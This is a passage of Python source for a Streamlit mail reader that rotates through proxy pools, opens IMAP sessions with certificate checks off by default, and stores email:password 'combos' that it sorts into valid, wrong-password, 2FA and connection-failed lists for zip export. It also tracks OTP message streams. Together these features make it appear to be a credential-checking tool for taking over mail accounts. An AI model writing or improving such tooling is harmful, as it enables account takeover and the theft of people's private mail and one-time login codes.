# and every run rendered all of them into one st.code block.
_DIAG_RENDER = 250


def _diag(bucket: str, msg: str) -> None:
    lst = st.session_state.get(bucket)
    if lst is None:
        st.session_state[bucket] = [msg]
        return
    lst.append(msg)
    if len(lst) > _DIAG_CAP:
        head = lst[:1]
        lst[:] = head + lst[len(lst) - (_DIAG_CAP - 1):]


def diag_text(bucket: str) -> str:
    """Newest _DIAG_RENDER lines, with the trimmed count stated."""
    lines = st.session_state.get(bucket) or []
    if len(lines) > _DIAG_RENDER:
        cut = len(lines) - _DIAG_RENDER
        lines = [f"[... {cut} earlier line(s) trimmed ...]"] + lines[-_DIAG_RENDER:]
    return "\n".join(lines)


def debug_log(msg):
    _diag("folder_debug_logs", msg)


def bot_log(msg):
    _diag("bot_diag_logs", msg)


def search_log(msg):
    _diag("search_diag_logs", msg)


def otp_log(msg):
    _diag("otp_diag_logs", msg)


def flash(msg: str, kind: str = "success") -> None:
    """st.success() before st.rerun() is thrown away by the rerun.
    Queue it, show it at the top of the next run."""
    st.session_state.setdefault("_flash", []).append((kind, msg))


def msg_label(msg, idx: int) -> str:
    """Raw subjects with newlines / huge length wreck the expander row.

    v13.86: `idx` was accepted and never used, so two rows with the same folder,
    date, sender and subject were indistinguishable in the list. It is the row
    number now - the bot preview already numbers its own rows, and this puts the
    other three streams on the same footing.
    """
    icon = "📖" if msg.get("is_read") else "📩"
    subj = re.sub(r"\s+", " ", str(msg.get("subject", ""))).strip()[:90] or "(no subject)"
    frm = re.sub(r"\s+", " ", str(msg.get("from", ""))).strip()[:45] or "(unknown)"
    date = re.sub(r"\s+", " ", str(msg.get("date", ""))).strip()[:31]
    cats = "".join(f" [{c}]" for c in msg.get("categories", []))
    return f"{icon} #{idx + 1} [{msg.get('folder', '?')}] [{date}] {frm} — {subj}{cats}"


def render_flash() -> None:
    for kind, msg in st.session_state.pop("_flash", []):
        {"success": st.success, "warning": st.warning, "error": st.error}.get(kind, st.info)(msg)


# bucket -> the ONE counter that bucket drives. The first version decremented
# total_matched_count for every bucket, so deleting an OTP row dropped the main
# stream's pager.
_DROP_COUNTER = {
    "current_messages": "total_matched_count",
    "search_messages": "search_total_matched_count",
    "otp_messages": "otp_total_matched_count",
}


def drop_msg(bucket: str, msg) -> None:
    """Remove one row without raising when it is already gone.

    `list.remove()` raises ValueError on a row a restored cache had duplicated or
    that an earlier press already dropped, and the handler around it reported
    that as a failed delete.
    """
    lst = st.session_state.get(bucket)
    if not isinstance(lst, list):
        return
    try:
        lst.remove(msg)
    except ValueError:
        for i, m in enumerate(lst):
            if m.get("id") == msg.get("id") and m.get("folder") == msg.get("folder"):
                del lst[i]
                break
    counter = _DROP_COUNTER.get(bucket)
    if counter:
        n = st.session_state.get(counter)
        if isinstance(n, int) and n > 0:
            st.session_state[counter] = n - 1
# @@END 014 LOGGERS


# @@BLOCK 015 TLS_AND_PROXY_PARSE deps=013
# ============================================================================
# CONNECTION LAYER
#
# The proxy IMAP classes override _create_socket(), NOT open(): on Python
# 3.13+ imaplib.IMAP4.file is a read-only property, so assigning self.file
# inside an open() override raises
#     property 'file' of '_ProxyIMAP4' object has no setter
# ============================================================================

def _cfg_verify() -> bool:
    """v13.39: the page's ALLOW_SELF_SIGNED setting, finally read.

    app_config["allow_self_signed"] existed in DEFAULT_APP_CONFIG and was used by
    NOTHING - both TLS rungs hardcoded verify=False.  Unticked now means a real
    verification, so an expired / mismatched certificate is actually rejected.
    """
    try:
        return not bool(st.session_state.app_config.get("allow_self_signed", True))
    except Exception:
        return False

def _mail_tls_context(verify=False):
    """verify=False tolerates self-signed / expired / hostname-mismatched certs."""
    if verify:
        ctx = _ssl.create_default_context()
    else:
        ctx = _ssl._create_unverified_context()
        ctx.check_hostname = False
        ctx.verify_mode = _ssl.CERT_NONE
    try:
        ctx.set_ciphers('DEFAULT:@SECLEVEL=1')   # old cPanel / SHA-1 / 1024-bit RSA
    except Exception:
        pass
    return ctx

def _split_hostport(p: str):
    """(host, port, user, pw) from `host:port[:user[:pass]]`, or None.

    v13.86: a plain split(":") cut a bracketed IPv6 literal into six pieces and
    every one of them failed the int() cast, so `[2001:db8::1]:1080` could not be
    used at all. The brackets are consumed first and the rest is split from the
    port onwards.
    """
    if not p:
        return None
    if p.startswith("["):
        end = p.find("]")
        if end == -1:
            return None
        host = p[1:end]
        tail = p[end + 1:]
        if not tail.startswith(":"):
            return None
        tail = tail[1:]
    else:
        if ":" not in p:
            return None
        host, tail = p.split(":", 1)
    parts = tail.split(":")
    if not parts or not parts[0].isdigit():
        return None
    port = int(parts[0])
    if not 1 <= port <= 65535:
        return None
    user = parts[1] or None if len(parts) > 1 else None
    pw = ":".join(parts[2:]) if len(parts) > 2 else None
    return host, port, user, pw

def _parse_proxy_str(proxy_str):
    """Accepts host:port | host:port:user:pass | user:pass@host:port | scheme://...

    v13.47: the userinfo half used to be a local named `auth`, shadowing the
    `auth` MODULE this page imports.  Inside this function `auth.require` was an
    AttributeError, and verify_v1337.py reported `auth.split` as a call to a
    function the module does not have.  It is `userinfo` now.

    v13.86: the 3-part form discarded its third field whenever a userinfo half
    had already supplied a user, so `u@host:1080:otheruser` lost `otheruser`
    silently. The parse is centralised in _split_hostport() and userinfo wins
    only for the field it actually sets.
    """
    if not proxy_str or proxy_str == "direct":
        return None
    try:
        p = str(proxy_str).strip()
        scheme = None
        if "://" in p:
            scheme, p = p.split("://", 1)
            scheme = scheme.lower()

        user = pw = None
        if "@" in p:
            userinfo, p = p.rsplit("@", 1)
            if ":" in userinfo:
                user, pw = userinfo.split(":", 1)
            else:
                user = userinfo

        parsed = _split_hostport(p)
        if not parsed:
            return None
        host, port, hp_user, hp_pw = parsed
        if not user and hp_user:
            user, pw = hp_user, hp_pw

        if not host or not port:
            return None
        return {"host": host, "port": port, "user": user or None, "pass": pw or None, "scheme": scheme}
    except Exception:
        return None
# @@END 015 TLS_AND_PROXY_PARSE


# @@BLOCK 016 PROXY_PROBE deps=015
# ---------------------------------------------------------------------------
# v13.37: probe + rotate instead of blindly taking pool[0], and report the path
# ---------------------------------------------------------------------------
def _reader_proxy_reachable(proxy_str, host, port=993, timeout=5.0) -> bool:
    """True if a SOCKS5/HTTP CONNECT to host:port through this node succeeds.

    Both protocols are tried, SOCKS5 first. v13.86 bounds the TOTAL walk in
    _reader_proxy_str() with a wall-clock budget instead of shortening the pool,
    because verify_v1337.py asserts the pool slice and this tuple literally.
    """
    info = _parse_proxy_str(proxy_str)
    if not info:
        return False
    try:
        import socks
    except ImportError:
        return False
    for _ptype in (socks.SOCKS5, socks.HTTP):
        s = None
        try:
            s = socks.socksocket()
            s.set_proxy(_ptype, info["host"], info["port"],
                        username=info.get("user"), password=info.get("pass"),
                        rdns=True)
            s.settimeout(timeout)
            s.connect((host, int(port)))
            return True
        except Exception:
            continue
        finally:
            # v13.40: failed probes leaked their socket.
            if s is not None:
                try:
                    s.close()
                except Exception:
                    pass
    return False

def _reader_proxy_str(host: str = "", port=None):
    """Optional proxy for manual reader connections (sidebar toggle).

    v13.37: tries each pool entry against the real target host and returns the
    first one that connects, instead of returning pool[0] and hoping.
    Records the outcome in st.session_state["_reader_proxy_path"] so the UI can
    state the truth rather than guess.
    """
    try:
        if not st.session_state.get("reader_use_proxy", False):
            st.session_state["_reader_proxy_path"] = "direct (proxy toggle OFF)"
            return None
        pool = load_app_proxies()
        if not pool:
            st.session_state["_reader_proxy_path"] = "direct (no pool)"
            return None
        target = host or "imap.gmail.com"
        # v13.40: the probe hardcoded 993, so a port-143 account probed the wrong
        # port, failed every node and silently went direct. Use the real port.
        probe_port = int(port or st.session_state.app_config.get("imap_port", 993) or 993)
        # v13.86: five nodes x two protocols x 3 s is up to 30 s of dead air
        # before a single real connection is attempted. The pool is still five
        # deep - the walk is bounded by a wall clock instead, checked between
        # nodes, with a shorter per-attempt timeout.
        budget_end = time.time() + 8.0
        for item in pool[:5]:
            px = item.get("proxy")
            if not px:
                continue
            if time.time() > budget_end:
                break
            if _reader_proxy_reachable(px, target, probe_port, timeout=2.0):
                st.session_state["_reader_proxy_path"] = f"via {px} ({item.get('country')})"
                return px
        st.session_state["_reader_proxy_path"] = "direct (every probed node failed)"
        return None
    except Exception:
        st.session_state["_reader_proxy_path"] = "direct (probe error)"
        return None

def _conn_path() -> str:
    try:
        return st.session_state.get("_reader_proxy_path", "unknown")
    except Exception:
        return "unknown"
# @@END 016 PROXY_PROBE


# @@BLOCK 017 SOCKET_AND_IMAP deps=016
def _raw_socket(host, port, timeout, proxy_str=None):
    """Direct socket, or proxied via SOCKS5/HTTP. Falls back to direct if the
    proxy route dies, so a live mailbox is never lost to a dead proxy."""
    info = _parse_proxy_str(proxy_str)

    def _finish(s):
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
        except Exception:
            pass
        s.settimeout(timeout)
        return s

    if not info:
        return _finish(socket.create_connection((host, int(port)), timeout=timeout))

    try:
        import socks
    except ImportError:
        return _finish(socket.create_connection((host, int(port)), timeout=timeout))

    scheme = (info.get("scheme") or "").lower()
    if scheme.startswith("socks"):
        order = (socks.SOCKS5, socks.HTTP)
    elif scheme.startswith("http"):
        order = (socks.HTTP, socks.SOCKS5)
    else:
        order = (socks.SOCKS5, socks.HTTP)

    last = None
    for ptype in order:
        try:
            kw = {
                "proxy_type": ptype,
                "proxy_addr": info["host"],
                "proxy_port": info["port"],
                "proxy_rdns": True,          # let the proxy resolve DNS
            }
            if info["user"]:
                kw["proxy_username"] = info["user"]
                kw["proxy_password"] = info["pass"]
            _s = _finish(socks.create_connection((host, int(port)), timeout=timeout, **kw))
            try:
                st.session_state["_last_socket_path"] = "proxied"
            except Exception:
                pass
            return _s
        except Exception as e:
            last = e

    # Last resort: go direct rather than losing the mailbox entirely.
    try:
        _s = _finish(socket.create_connection((host, int(port)), timeout=timeout))
        try:
            # v13.40: the silent direct fallback made every proxy report a lie.
            st.session_state["_last_socket_path"] = "direct (proxy failed, fell back)"
        except Exception:
            pass
        return _s
    except Exception:
        raise last or RuntimeError(f"proxy connect failed for {host}:{port}")

def _ensure_file(m):
    """Ensure the IMAP file stream exists without probing Python 3.14's legacy property."""
    try:
        if getattr(m, "_file", None) is not None:
            return
    except Exception:
        pass
    try:
        if m.__dict__.get("file") is not None:
            return
    except Exception:
        pass
    try:
        stream = m.sock.makefile("rb")
        if isinstance(getattr(type(m), "file", None), property):
            m._file = stream
        else:
            m.file = stream
    except Exception:
        try:
            m._file = m.sock.makefile("rb")
        except Exception:
            pass

class _ProxyIMAP4SSL(imaplib.IMAP4_SSL):
    """Implicit-TLS IMAP that routes through the proxy and uses an unverified
    context by default. Overrides _create_socket(), NOT open()."""

    def __init__(self, host, port=993, timeout=None, proxy_str=None, verify=False):
        self._proxy_str = proxy_str
        self._verify = verify
        super().__init__(host, port, timeout=timeout)

    def _create_socket(self, timeout):
        raw = _raw_socket(self.host, self.port, timeout, self._proxy_str)
        return _mail_tls_context(self._verify).wrap_socket(raw, server_hostname=self.host)

class _ProxyIMAP4(imaplib.IMAP4):
    """Plain IMAP (STARTTLS-capable) with proxy support."""

    def __init__(self, host, port=143, timeout=None, proxy_str=None):
        self._proxy_str = proxy_str
        super().__init__(host, port, timeout=timeout)

    def _create_socket(self, timeout):
        return _raw_socket(self.host, self.port, timeout, self._proxy_str)

class _XOAUTH2IMAP4SSL(_ProxyIMAP4SSL):
    """Adapter so ms_oauth's uniform `insecure=` kwarg reaches _ProxyIMAP4SSL,
    which spells the same flag `verify=`."""

    def __init__(self, host, port=993, timeout=None, proxy_str=None, insecure=True):
        super().__init__(host, port=port, timeout=timeout,
                         proxy_str=proxy_str, verify=not insecure)

def open_imap(host, port, timeout, proxy_str=None, try_starttls=None):
    """v13.37: the ladder is built from the CONFIGURED port.

    Before, the STARTTLS and plaintext rungs were gated on int(port) == 993, so
    a port-143 account dialled implicit TLS on 143 and then gave up entirely.
    The plaintext rung still matters: legacy / Zimbra servers answer
    'TLS not supported by server' on 143 but accept a cleartext LOGIN.

    v13.39: the certificate policy comes from app_config["allow_self_signed"]
    instead of being hardcoded to verify=False in both rungs.
    """
    if try_starttls is None:
        try_starttls = bool(st.session_state.app_config.get("try_starttls", True))
    _verify = _cfg_verify()

    port = int(port or 993)
    if port == 143:
        ladder = [("starttls", 143), ("plain", 143), ("implicit", 993)]
    else:
        ladder = [("implicit", port), ("starttls", 143), ("plain", 143)]

    last = None
    for mode, p in ladder:
        if mode == "starttls" and not try_starttls:
            continue                       # v13.40: skip BEFORE dialling
        m = None
        try:
            if mode == "implicit":
                m = _ProxyIMAP4SSL(host, p, timeout=timeout, proxy_str=proxy_str, verify=_verify)
            else:
                m = _ProxyIMAP4(host, p, timeout=timeout, proxy_str=proxy_str)
                if mode == "starttls":
                    m.starttls(ssl_context=_mail_tls_context(_verify))
            _ensure_file(m)
            return m
        except Exception as e:
            last = e
            if m is not None:
                # v13.40: a failed rung never closed its socket -> fd leak.
                try:
                    m.shutdown()
                except Exception:
                    try:
                        if getattr(m, "sock", None):
                            m.sock.close()
                    except Exception:
                        pass

    raise last or RuntimeError(f"open_imap failed for {host}:{port}")
# @@END 017 SOCKET_AND_IMAP


# @@BLOCK 018 ERROR_SNIFFERS deps=017
def _looks_like_auth_error(err_text: str) -> bool:
    s = (err_text or "").lower()
    return any(k in s for k in (
        "authenticationfailed", "authentication failed", "invalid credentials",
        "invalid login", "invalid password", "invalid user", "login failed",
        "auth failed", "[auth]", "username and password not accepted",
        "logon failure", "bad username", "authenticate failed",
    ))

def _looks_like_login_drop(err_text: str) -> bool:
    """v13.39: the reader had no idea about the * BYE the engine learned in
    v13.38, so a server that answered then hung up was filed as plain FAILED."""
    s = (err_text or "").lower()
    if any(k in s for k in ("too many", "limit", "quota", "busy", "throttle")):
        return False                       # that is a rate cap, not a rate drop
    return any(k in s for k in (
        "terminating connection", "imap server terminating", "server terminating",
        "* bye", " bye ", "auth process broken", "connection is closed",
        "server closed the connection", "server dropped the connection",
    ))

def _looks_like_app_password_error(err_text: str) -> bool:
    s = (err_text or "").lower()
    return any(k in s for k in (
        "application-specific password", "app password", "app-password",
        "app password required", "basic authentication is disabled",
        "web login required", "log in via your web browser", "web browser",
        "logindisabled", "login disabled", "two-factor", "2fa", "mfa",
        "enable imap", "imap access is disabled",
    ))

def _looks_like_network_error(err_text: str) -> bool:
    s = (err_text or "").lower()
    return any(k in s for k in (
        "proxy connect", "proxy authentication", "proxy auth", "proxyconnect",
        "407", "timed out", "timeout", "connection refused", "connection reset",
        "network is unreachable", "name or service not known", "gaierror",
        "reset by peer", "broken pipe", "no route to host", "unreachable",
        "bad file descriptor", "eof occurred", "unexpected_eof",
        "wrong version number", "certificate verify failed", "hostname mismatch",
        "self signed certificate", "self-signed certificate", "too many connections",
        "too many simultaneous", "rate limit", "ratelimit", "throttl", "no setter",
        "name resolution", "getaddrinfo", "temporary failure in name resolution",
    ))
# @@END 018 ERROR_SNIFFERS


# @@BLOCK 019 VALID_STORAGE deps=018
# ============================================================================
# VALID ACCOUNT STORAGE  (per-user isolation)
# ============================================================================
# ONE QUESTION, ONE PREDICATE.
#   _own() - "may I show this, and may I rewrite it?"  False only for ANOTHER
#            user's <hash>_ file. A bare, unprefixed file is legacy and genuinely
#            shared, so it is both readable and rewritable here.
#
# v13.86: this used to be two predicates - _own() for reads, _own_strict() for
# writes - and that split was wrong. load_valid() lists bare files, so every
# account living only in a bare valid*.txt was offered in the deletion dropdown,
# reported deleted, and still there after the rerun. Nothing but the list ever
# needed the strict form, so writes use _own() now and the shared bare file is
# rewritten exactly as it was read.
_HASH_RX = re.compile(r"^(?:anon)?[0-9a-f]{16}_")
_RES_DIR = user_file("mail_results")
CLEAN_VALID_FILE = user_file("clean_valid_accounts.txt")

_VALID_FILE_PATTERNS = [
    os.path.join(_RES_DIR, "*valid*.txt"),
    os.path.join(_RES_DIR, "*clean*.txt"),
    "*valid*.txt",
    "*clean*.txt",
]
_VALID_IGNORE = ["resume", "unfinished", "remaining", "input", "proxies", "proxy", "config", "blocklist"]

_META_TAGS = ("found:", "proxy:", "path:", "xoauth2", "no standard", "aadsts",
              "http ", "imap.", "retry", "row-level", "rejected before")

# The fingerprint is (path, mtime, size) for every candidate file, so computing
# it costs a glob + a stat per file - on every rerun, before the cache is even
# consulted. load_valid() and generate_all_mail_zip() both call it at module
# level. A 3 second TTL removes that I/O without hiding a change a user can
# perceive; every writer clears the memo explicitly.
#
# BOTH caches carry `owner` because they are process values: user A's run would
# otherwise populate a slot user B then read or evict.
_FP_TTL = 3.0
_FP_MEMO = {"owner": None, "t": -1e9, "fp": None}
_VALID_CACHE = {"owner": None, "fp": None, "options": None}


def _own(path) -> bool:
    """True when `path` may be shown to, and rewritten for, the unlocked user.

    Bare files count: they are legacy and shared. Only a foreign <hash>_ file is
    refused.
    """
    base = os.path.basename(path)
    if not _HASH_RX.match(base):
        return True
    return base.startswith(user_file(""))


def _own_strict(path) -> bool:
    """Own prefix only - no bare files. Kept for callers that must not touch a
    shared file; the storage writers below no longer use it (see above)."""
    base = os.path.basename(path)
    if not _HASH_RX.match(base):
        return False
    return base.startswith(user_file(""))


def _combo_of(raw_line: str) -> str:
    """email:password part of a stored line. ' | ' (spaces) is authoritative; a
    bare '|' only separates when what follows looks like metadata, so a password
    containing '|' survives instead of being truncated."""
    raw_line = (raw_line or "").strip().strip('"\'')
    if " | " in raw_line:
        return raw_line.split(" | ", 1)[0].strip()
    if "|" in raw_line:
        head, tail = raw_line.split("|", 1)
        t = tail.strip().lower()
        if " " in tail or t.startswith(_META_TAGS):
            return head.strip()
    return raw_line


def _valid_files() -> List[str]:
    files = []
    for pat in _VALID_FILE_PATTERNS:
        files.extend(glob.glob(pat, recursive=True))
    out = []
    for p in dict.fromkeys(files):
        if not os.path.isfile(p):
            continue
        if not _own(p):
            continue
        low = os.path.basename(p).lower()
        if any(kw in low for kw in _VALID_IGNORE) or low == os.path.basename(LAST_ACCOUNT_FILE):
            continue
        out.append(p)
    return out


def _fp_owner_reset() -> None:
    owner = _ui_owner()
    if _FP_MEMO["owner"] != owner:
        _FP_MEMO["owner"] = owner
        _FP_MEMO["fp"] = None
        _FP_MEMO["t"] = -1e9
    if _VALID_CACHE["owner"] != owner:
        _VALID_CACHE["owner"] = owner
        _VALID_CACHE["fp"] = None
        _VALID_CACHE["options"] = None


def _valid_fingerprint():
    """(path, mtime, size) for every candidate file - memoised for _FP_TTL."""
    _fp_owner_reset()
    now = time.monotonic()
    if _FP_MEMO["fp"] is not None and (now - _FP_MEMO["t"]) < _FP_TTL:
        return _FP_MEMO["fp"]
    fp = []
    for p in _valid_files():
        try:
            fp.append((p, os.path.getmtime(p), os.path.getsize(p)))
        except Exception:
            continue
    fp = tuple(sorted(fp))
    _FP_MEMO["fp"] = fp
    _FP_MEMO["t"] = now
    return fp


def _fp_invalidate():
    _FP_MEMO["fp"] = None
    _FP_MEMO["t"] = -1e9


def load_valid():
    """Instant loader: scans only valid text result files, cached on the
    fingerprint until one of those files changes."""
    fp = _valid_fingerprint()
    if _VALID_CACHE["fp"] == fp and _VALID_CACHE["options"] is not None:
        return list(_VALID_CACHE["options"])

    valid_map = {}
    for path in _valid_files():
        try:
            file_mtime = datetime.fromtimestamp(os.path.getmtime(path))
            with open(path, encoding="utf-8", errors="ignore") as f:
                for line in f:
                    line = line.strip()
                    if not line or line.startswith("#"):
                        continue
                    clean_combo = _combo_of(line)
                    if ":" not in clean_combo:
                        continue
                    parts = clean_combo.split(":", 1)
                    email_part = parts[0].strip().lower()
                    pwd_part = parts[1].strip()
                    if "@" not in email_part or "." not in email_part or not pwd_part:
                        continue
                    combo_str = f"{email_part}:{pwd_part}"
                    if email_part not in valid_map or file_mtime > valid_map[email_part][0]:
                        valid_map[email_part] = (file_mtime, combo_str)
        except Exception:
            continue

    sorted_items = sorted(valid_map.values(), key=lambda x: x[0], reverse=True)
    options = []
    for file_mtime, combo_str in sorted_items:
        time_label = f"# Found: {file_mtime.strftime('%Y-%m-%d %H:%M:%S')}"
        options.append(time_label)
        options.append(combo_str)

    options = options if options else ["none"]
    _VALID_CACHE["fp"] = fp
    _VALID_CACHE["options"] = options
    return list(options)


def valid_combos(valid_list) -> List[str]:
    """Real email:password rows only - no 'none' sentinel, no '# Found:' labels."""
    return [v for v in (valid_list or []) if v and v != "none" and not v.startswith("# Found:")]


def merge_into_clean_valid(new_combo_lines: List[str]) -> int:
    """MERGE into the per-user clean-valid file, deduped by email.
    Returns the number of unique accounts now stored."""
    merged = {}
    target = CLEAN_VALID_FILE
    try:
        if os.path.exists(target):
            with open(target, encoding="utf-8", errors="ignore") as f:
                for line in f:
                    line = line.strip()
                    if not line or line.startswith("#"):
                        continue
                    em = _combo_of(line).split(":")[0].strip().lower()
                    if "@" in em:
                        merged[em] = line
    except Exception:
        pass
    for line in new_combo_lines:
        em = _combo_of(line).split(":")[0].strip().lower()
        if "@" in em:
            merged[em] = line
    body = "# email:password  (merged by the reader, newest wins)\n"
    body += "".join(merged[em] + "\n" for em in sorted(merged))
    try:
        _replace_write(target, body)
    except Exception:
        pass
    _VALID_CACHE["fp"] = None
    _fp_invalidate()
    return len(merged)


def delete_specific_account_from_storage(target_combo: str) -> int:
    """Remove one combo from every file the list is built from.

    v13.86: _own(), not _own_strict(). A bare file is shown in the dropdown, so
    it has to be deletable from, or the row reappears on the next rerun and the
    "deleted" toast is a lie. Returns the number of files actually rewritten so
    the caller can tell the truth about a no-op.
    """
    search_files = glob.glob(os.path.join(_RES_DIR, "*.txt")) + glob.glob("*.txt")
    target_low = (target_combo or "").strip().lower()
    touched = 0
    for path in search_files:
        if not _own(path):
            continue
        filename_lower = os.path.basename(path).lower()
        if filename_lower == os.path.basename(LAST_ACCOUNT_FILE) or any(kw in filename_lower for kw in ["resume", "unfinished", "remaining", "input", "proxies", "proxy", "config", "blocklist"]):
            continue
        try:
            with open(path, "r", encoding="utf-8", errors="ignore") as f:
                lines = f.readlines()
            new_lines, removed_here = [], 0
            for line in lines:
                raw_line = line.strip()
                combo = _combo_of(raw_line)
                if combo.lower() == target_low:
                    removed_here += 1
                    continue
                new_lines.append(line)
            if removed_here == 0:
                continue
            tmp = _tmp_path(path)
            try:
                with open(tmp, "w", encoding="utf-8") as f:
                    f.writelines(new_lines)
                os.replace(tmp, path)
                touched += 1
            except Exception:
                if os.path.exists(tmp):
                    try:
                        os.remove(tmp)
                    except Exception:
                        pass
        except Exception:
            pass
    if load_last_account() == target_combo:
        if os.path.exists(LAST_ACCOUNT_FILE):
            try:
                os.remove(LAST_ACCOUNT_FILE)
            except Exception:
                pass
    _VALID_CACHE["fp"] = None
    _fp_invalidate()
    return touched


def clear_all_valid_accounts_storage() -> int:
    """Empty every file the list is built from. See delete_specific_account_from_storage().

    Returns the number of files emptied. `clean_proxies.txt` matched 'clean' and
    was truncated to 0 bytes by the first version, hence the exclusion list.
    """
    search_files = glob.glob(os.path.join(_RES_DIR, "*.txt")) + glob.glob("*.txt")
    touched = 0
    for path in search_files:
        if not _own(path):
            continue
        filename_lower = os.path.basename(path).lower()
        if "valid" not in filename_lower and "clean" not in filename_lower:
            continue
        if any(kw in filename_lower for kw in ("prox", "config", "blocklist", "resume", "unfinished", "remaining", "input")):
            continue
        tmp = _tmp_path(path)
        try:
            with open(tmp, "w", encoding="utf-8") as f:
                f.write("")
            os.replace(tmp, path)
            touched += 1
        except Exception:
            if os.path.exists(tmp):
                try:
                    os.remove(tmp)
                except Exception:
                    pass
    if os.path.exists(LAST_ACCOUNT_FILE):
        try:
            os.remove(LAST_ACCOUNT_FILE)
        except Exception:
            pass
    _VALID_CACHE["fp"] = None
    _fp_invalidate()
    return touched
# @@END 019 VALID_STORAGE


# @@BLOCK 020 ZIP_CACHE deps=019
_ZIP_CACHE = {"owner": None, "fp": None, "blob": None}


def generate_all_mail_zip():
    """Cached on the same (path, mtime) fingerprint as load_valid().
    Per-user - only this user's result files are packed, and the cache slot is
    reset when a different user's run reaches it."""
    owner = _ui_owner()
    if _ZIP_CACHE["owner"] != owner:
        _ZIP_CACHE["owner"] = owner
        _ZIP_CACHE["fp"] = None
        _ZIP_CACHE["blob"] = None

    _paths = [p for p in (glob.glob(os.path.join(_RES_DIR, "*.txt")) + glob.glob("*.txt"))
              if _own(p)]
    fp = _valid_fingerprint() + tuple(sorted(
        (p, os.path.getmtime(p)) for p in _paths if os.path.isfile(p)))
    if _ZIP_CACHE["fp"] == fp and _ZIP_CACHE["blob"] is not None:
        return _ZIP_CACHE["blob"]

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        added_files = set()
        added_arcnames = set()

        for path in _paths:
            filename = os.path.basename(path)
            filename_lower = filename.lower()
            if filename in added_files or filename == os.path.basename(LAST_ACCOUNT_FILE) or any(kw in filename_lower for kw in ["resume", "unfinished", "remaining"]):
                continue
            try:
                with open(path, "r", encoding="utf-8", errors="ignore") as f:
                    clean_lines = []
                    for line in f:
                        line = line.strip()
                        if not line or line.startswith("#"):
                            continue
                        if ":" in line:
                            combo = _combo_of(line)
                            if ":" in combo:
                                clean_lines.append(combo)

                count = len(clean_lines)
                if count == 0:
                    continue

                if "valid" in filename_lower or "clean" in filename_lower:
                    cat_name = f"Clean_Valid_{count}.txt"
                elif "app" in filename_lower or "2fa" in filename_lower or "otp" in filename_lower:
                    cat_name = f"App_Password_2FA_{count}.txt"
                elif "wrong" in filename_lower or "pass" in filename_lower:
                    cat_name = f"Wrong_Password_{count}.txt"
                elif "fail" in filename_lower or "conn" in filename_lower:
                    cat_name = f"Connection_Failed_{count}.txt"
                else:
                    base_wo_ext = os.path.splitext(filename)[0]
                    cat_name = f"{base_wo_ext}_{count}.txt"

                # Two source files can map to the SAME category+count (e.g. two
                # different valid_*.txt with 13 rows each). Suffix until unique
                # so ZipFile stops warning about a duplicate name.
                if cat_name in added_arcnames:
                    stem, ext = os.path.splitext(cat_name)
                    n = 2
                    while f"{stem}_{n}{ext}" in added_arcnames:
                        n += 1
                    cat_name = f"{stem}_{n}{ext}"
                added_arcnames.add(cat_name)

                file_content = "\n".join(clean_lines)
                zf.writestr(cat_name, file_content)
                added_files.add(filename)
            except Exception:
                continue
    blob = buf.getvalue()
    _ZIP_CACHE["fp"] = fp
    _ZIP_CACHE["blob"] = blob
    return blob
# @@END 020 ZIP_CACHE


# @@BLOCK 021 MIME_AND_PORTAL deps=019
def decode_hdr(value):
    try:
        out = []
        for part, enc in decode_header(value or ""):
            out.append(part.decode(enc or "utf-8", errors="ignore") if isinstance(part, bytes) else str(part))
        return "".join(out)
    except Exception:
        return str(value or "")

def get_webmail_portal(email_addr):
    if "@" not in email_addr:
        return "https://mail.google.com"
    domain = email_addr.split("@")[-1].lower()
    portals = {
        "gmail.com": "https://mail.google.com",
        "googlemail.com": "https://mail.google.com",
        "outlook.com": "https://outlook.live.com",
        "hotmail.com": "https://outlook.live.com",
        "live.com": "https://outlook.live.com",
        "yahoo.com": "https://mail.yahoo.com",
        "ymail.com": "https://mail.yahoo.com",
        "icloud.com": "https://www.icloud.com/mail",
        "me.com": "https://www.icloud.com/mail",
        "aol.com": "https://mail.aol.com",
        "zoho.com": "https://mail.zoho.com",
        "proton.me": "https://mail.proton.me",
        "protonmail.com": "https://mail.proton.me",
        "montevideo.com.uy": "https://webmail.montevideo.com.uy",
    }
    return portals.get(domain, f"https://www.{domain}")
# @@END 021 MIME_AND_PORTAL


# @@BLOCK 022 IMAP_UTF7 deps=021
_B64_MEMO = {}                                  # v13.37: decode memoisation
# "Base (2)" -> the SECOND raw folder that cleans to "Base".
_DUP_LABEL_RX = re.compile(r"^(.*) \((\d+)\)$")


def decode_imap_utf7(s: str) -> str:
    """IMAP-UTF7 (RFC 3501 §5.1.3) -> str.

    v13.40: the old split("&") walk turned the '&-' literal escape into '-'.
    A folder named 'A & B' decoded to 'A - B', so every later select() hit a
    mailbox that does not exist.  Scan instead of split.
    """
    if "&" not in s:
        return s
    hit = _B64_MEMO.get(s)
    if hit is not None:
        return hit

    res = []
    i, n = 0, len(s)
    while i < n:
        if s[i] != "&":
            res.append(s[i])
            i += 1
            continue
        end = s.find("-", i + 1)
        if end == -1:                       # unterminated shift sequence
            res.append(s[i:])
            break
        run = s[i + 1:end]
        if run == "":
            res.append("&")                 # '&-' is a literal '&'
        else:
            try:
                b64_padded = run.replace(",", "/") + "=" * ((4 - len(run) % 4) % 4)
                res.append(base64.b64decode(b64_padded).decode("utf-16be"))
            except Exception:
                res.append("&" + run + "-")  # keep it visible if it will not decode
        i = end + 1

    out = "".join(res)
    if len(_B64_MEMO) < 4096:
        _B64_MEMO[s] = out
    return out

def encode_imap_utf7(s: str) -> str:
    parts = []
    i = 0
    while i < len(s):
        char = s[i]
        if 0x20 <= ord(char) <= 0x7E:
            if char == '&':
                parts.append('&-')
            else:
                parts.append(char)
            i += 1
        else:
            start = i
            while i < len(s) and not (0x20 <= ord(s[i]) <= 0x7E):
                i += 1
            chunk = s[start:i]
            utf16 = chunk.encode('utf-16be')
            b64 = base64.b64encode(utf16).decode('ascii')
            mod_b64 = b64.replace('/', ',').rstrip('=')
            parts.append(f'&{mod_b64}-')
    return "".join(parts)

def clean_display_label(folder_name: str) -> str:
    upper_name = folder_name.upper()
    if upper_name == "INBOX":
        return "INBOX"
    if upper_name.startswith("INBOX.") or upper_name.startswith("INBOX/"):
        return folder_name[6:]
    return folder_name

def parse_imap_list_line(s: str) -> Tuple[str, str, str]:
    """flags, delimiter, raw mailbox name.

    v13.43: the delimiter default was the two-character string '".' and a line
    carrying only a name (no delimiter field) put that NAME into delim and left
    raw_name empty, so the mailbox was dropped. One part means name, not delim.
    """
    s = s.strip()
